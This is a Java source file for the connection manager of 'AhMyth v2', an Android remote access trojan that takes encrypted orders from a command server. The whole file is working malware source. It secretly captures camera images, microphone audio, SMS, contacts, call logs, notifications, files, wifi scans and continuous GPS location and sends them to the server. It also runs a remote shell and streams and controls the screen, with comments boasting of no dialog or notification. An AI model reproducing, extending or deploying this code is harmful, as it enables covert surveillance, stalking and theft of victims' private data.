package ahmyth.mine.king.ahmyth;

import org.json.JSONObject;
import io.socket.emitter.Emitter;
import io.socket.client.Socket;

import android.content.Context;
import android.util.Log;
import android.os.Handler;
import android.os.Looper;

import java.lang.reflect.Method;

/**
 * AhMyth v2 connection manager.
 *
 * Changes vs the original:
 *  - robust reconnection with exponential backoff (no more infinite recursion)
 *  - encrypted orders/responses: server sends {"d": "<aes-b64>"} on "order",
 *    client replies with an aes-b64 string payload (SecurityManager)
 *  - new commands:
 *      x0000ca  camera: extra="camList"|"snapFront"|"snapBack"|"0"|"1"
 *      x0000fm  files:  extra="ls"|"dl"|"up" (upload)
 *      x0000sm  sms:    extra="ls"|"sendSMS"
 *      x0000cl  call logs
 *      x0000cn  contacts
 *      x0000mc  mic recording
 *      x0000lm  location: one-shot, plus tracking frames from LocationTracker
 *      x0000nt  notifications   (new)
 *      x0000ap  installed apps  (new)
 *      x0000wf  wifi scan       (new)
 *      x0000sh  remote shell    (new)
 *      x0000lt  gps tracking start/stop/status (new)
 */
public class ConnectionManager {

    public static Context context;

    private static Socket ioSocket;
    private static FileManager fm = new FileManager();

    private static final Handler handler = new Handler(Looper.getMainLooper());
    private static int reconnectAttempt = 0;
    private static final long[] BACKOFF_MS = {2000, 5000, 10000, 30000, 60000};

    // ------------------------------------------------------------- context

    public static void startAsync(Context con) {
        try {
            context = con;
            sendReq();
        } catch (Exception ex) {
            scheduleRetry(con);
        }
    }

    public static void startContext() {
        try {
            findContext();
        } catch (Exception ignored) {
        }
    }

    private static void findContext() throws Exception {
        Class<?> activityThreadClass;
        try {
            activityThreadClass = Class.forName("android.app.ActivityThread");
        } catch (ClassNotFoundException e) {
            return; // no context
        }

        final Method currentApplication = activityThreadClass.getMethod("currentApplication");
        final Context ctx = (Context) currentApplication.invoke(null, (Object[]) null);

        if (ctx == null) {
            handler.post(new Runnable() {
                public void run() {
                    try {
                        Context c = (Context) currentApplication.invoke(null, (Object[]) null);
                        if (c != null)
                            startAsync(c);
                    } catch (Exception ignored) {
                    }
                }
            });
        } else {
            startAsync(ctx);
        }
    }

    /** Exponential backoff instead of recursive retry storms. */
    private static synchronized void scheduleRetry(final Context con) {
        long delay = BACKOFF_MS[Math.min(reconnectAttempt, BACKOFF_MS.length - 1)];
        reconnectAttempt++;
        Log.e("ahmyth", "reconnect in " + delay + "ms (attempt " + reconnectAttempt + ")");
        handler.postDelayed(new Runnable() {
            public void run() {
                try {
                    if (ioSocket != null) {
                        ioSocket.disconnect();
                        ioSocket = null;
                    }
                    startAsync(con);
                } catch (Exception ignored) {
                }
            }
        }, delay);
    }

    // ------------------------------------------------------------- socket

    public static void sendReq() {
        try {
            if (ioSocket != null && ioSocket.connected())
                return;

            ioSocket = IOSocket.getInstance().getIoSocket();

            ioSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    reconnectAttempt = 0;
                    Log.e("ahmyth", "connected to server");
                }
            });

            ioSocket.on(Socket.EVENT_CONNECT_ERROR, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.e("ahmyth", "connect error");
                }
            });

            ioSocket.on(Socket.EVENT_DISCONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    if (context != null)
                        scheduleRetry(context);
                }
            });

            ioSocket.on("ping", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    ioSocket.emit("pong");
                }
            });

            ioSocket.on("order", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    try {
                        JSONObject data = decodeOrder(args);
                        if (data == null) return;

                        String order = data.optString("order", "");
                        String extra = data.optString("extra", "");
                        Log.e("order", order + " " + extra);

                        switch (order) {
                            case "x0000ca": // camera
                                if (extra.equals("camList"))
                                    x0000ca(-1);
                                else if (extra.equals("snapFront"))
                                    CameraManager.snapByFacing(context, CameraManager.FACING_FRONT);
                                else if (extra.equals("snapBack"))
                                    CameraManager.snapByFacing(context, CameraManager.FACING_BACK);
                                else if (extra.equals("1"))
                                    x0000ca(1);
                                else if (extra.equals("0"))
                                    x0000ca(0);
                                break;
                            case "x0000fm": // file manager
                                if (extra.equals("ls"))
                                    x0000fm(0, data.optString("path", "/"));
                                else if (extra.equals("dl"))
                                    x0000fm(1, data.optString("path", ""));
                                else if (extra.equals("up"))
                                    x0000fm(2, data.optString("path", ""),
                                            data.optString("name", ""),
                                            data.optString("data", ""));
                                break;
                            case "x0000sm": // sms
                                if (extra.equals("ls"))
                                    x0000sm(0, null, null);
                                else if (extra.equals("sendSMS"))
                                    x0000sm(1, data.optString("to"), data.optString("sms"));
                                break;
                            case "x0000cl": // call logs
                                x0000cl();
                                break;
                            case "x0000cn": // contacts
                                x0000cn();
                                break;
                            case "x0000mc": // mic
                                x0000mc(data.optInt("sec", 10));
                                break;
                            case "x0000lm": // location (one-shot; tracking pushes its own)
                                x0000lm();
                                break;
                            case "x0000nt": // notifications (new)
                                emit("x0000nt", NotificationSniffer.getNotifications().toString());
                                break;
                            case "x0000ap": // installed apps (new)
                                emit("x0000ap", AppListManager.getAppList(context).toString());
                                break;
                            case "x0000wf": // wifi scan (new)
                                emit("x0000wf", WifiScanManager.getWifiList(context).toString());
                                break;
                            case "x0000sh": // remote shell (new)
                                final String cmd = data.optString("cmd", "");
                                new Thread(new Runnable() {
                                    public void run() {
                                        emit("x0000sh", ShellManager.exec(cmd).toString());
                                    }
                                }).start();
                                break;
                            case "x0000lt": // gps tracking (new)
                                if (extra.equals("start"))
                                    LocationTracker.start(context, data.optInt("sec", 30));
                                else if (extra.equals("stop"))
                                    LocationTracker.stop(context);
                                else {
                                    JSONObject st = new JSONObject();
                                    st.put("track", true);
                                    st.put("tracking", LocationTracker.isTracking());
                                    emit("x0000lt", st.toString());
                                }
                                break;
                            case "x0000sc": // live screen + control (new)
                                if (extra.equals("start")) {
                                    if (ScreenSniffer.isPermissionGranted(context))
                                        ScreenSniffer.start();   // discreet: no dialog, no notif
                                    else
                                        ScreenStreamer.start(context); // fallback: MediaProjection
                                } else if (extra.equals("stop")) {
                                    ScreenSniffer.stop();
                                    ScreenStreamer.stop();
                                } else if (extra.equals("tap")) {
                                    double rx = data.optDouble("rx", 0.5);
                                    double ry = data.optDouble("ry", 0.5);
                                    if (ScreenSniffer.isPermissionGranted(context)) {
                                        ScreenSniffer.tap(rx, ry); // gesture: no root needed
                                    } else {
                                        final int W = context.getResources().getDisplayMetrics().widthPixels;
                                        final int H = context.getResources().getDisplayMetrics().heightPixels;
                                        final String cmd = "input tap " + (int)(rx*W) + " " + (int)(ry*H);
                                        new Thread(new Runnable() {
                                            public void run() { ShellManager.execRoot(cmd); }
                                        }).start();
                                    }
                                } else if (extra.equals("key")) {
                                    ScreenSniffer.key(data.optString("key", "home"));
                                } else {
                                    JSONObject st = new JSONObject();
                                    st.put("screen", true);
                                    st.put("streaming", ScreenSniffer.isStreaming() || ScreenStreamer.isStreaming());
                                    st.put("consent", ScreenSniffer.hasProjectionReady() || ScreenSniffer.isPermissionGranted(context));
                                    st.put("mode", ScreenSniffer.isPermissionGranted(context) ? "accessibility" : "projection");
                                    emit("x0000sc", st.toString());
                                }
                                break;
                        }
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                }
            });

            ioSocket.connect();
        } catch (Exception ex) {
            Log.e("error", String.valueOf(ex.getMessage()));
            if (context != null)
                scheduleRetry(context);
        }
    }

    /** Accepts both encrypted {"d":...} and legacy plaintext order objects. */
    private static JSONObject decodeOrder(Object[] args) {
        try {
            Object a = args[0];
            if (a instanceof JSONObject) {
                JSONObject jo = (JSONObject) a;
                if (jo.has("d")) {
                    String json = SecurityManager.dec(jo.optString("d"));
                    return json == null ? null : new JSONObject(json);
                }
                return jo; // legacy plaintext
            }
            if (a instanceof String) {
                String json = SecurityManager.dec((String) a);
                return json == null ? null : new JSONObject(json);
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    /** Emit an event with an encrypted JSON payload. */
    private static void emit(String event, String json) {
        try {
            if (ioSocket != null && ioSocket.connected())
                ioSocket.emit(event, SecurityManager.enc(json));
        } catch (Exception ignored) {
        }
    }

    // ------------------------------------------------------------- handlers

    public static void x0000ca(int req) {
        if (req == -1) {
            JSONObject cameraList = new CameraManager(context).findCameraList();
            if (cameraList != null)
                emit("x0000ca", cameraList.toString());
        } else if (req == 1) {
            new CameraManager(context).startUp(1);
        } else if (req == 0) {
            new CameraManager(context).startUp(0);
        }
    }

    public static void x0000fm(int req, String path) throws Exception {
        x0000fm(req, path, null, null);
    }

    public static void x0000fm(int req, String path, String name, String b64) throws Exception {
        if (req == 0)
            emit("x0000fm", fm.walk(path).toString());
        else if (req == 1)
            fm.downloadFile(path);
        else if (req == 2)
            fm.uploadFile(path, name, b64); // upload from server (new)
    }

    public static void x0000sm(int req, String phoneNo, String msg) {
        if (req == 0)
            emit("x0000sm", SMSManager.getSMSList().toString());
        else if (req == 1) {
            boolean isSent = SMSManager.sendSMS(phoneNo, msg);
            JSONObject out = new JSONObject();
            try {
                out.put("sent", isSent);
            } catch (Exception ignored) {}
            emit("x0000sm", out.toString());
        }
    }

    public static void x0000cl() {
        emit("x0000cl", CallsManager.getCallsLogs().toString());
    }

    public static void x0000cn() {
        emit("x0000cn", ContactsManager.getContacts().toString());
    }

    public static void x0000mc(int sec) throws Exception {
        MicManager.startRecording(sec);
    }

    public static void x0000lm() throws Exception {
        android.os.Looper.prepare();
        LocManager gps = new LocManager(context);
        JSONObject location = new JSONObject();
        location.put("track", false);
        if (gps.canGetLocation()) {
            double latitude = gps.getLatitude();
            double longitude = gps.getLongitude();
            Log.e("loc", latitude + "   ,  " + longitude);
            location.put("enable", true);
            location.put("lat", latitude);
            location.put("lng", longitude);
        } else {
            location.put("enable", false);
        }
        emit("x0000lm", location.toString());
    }
}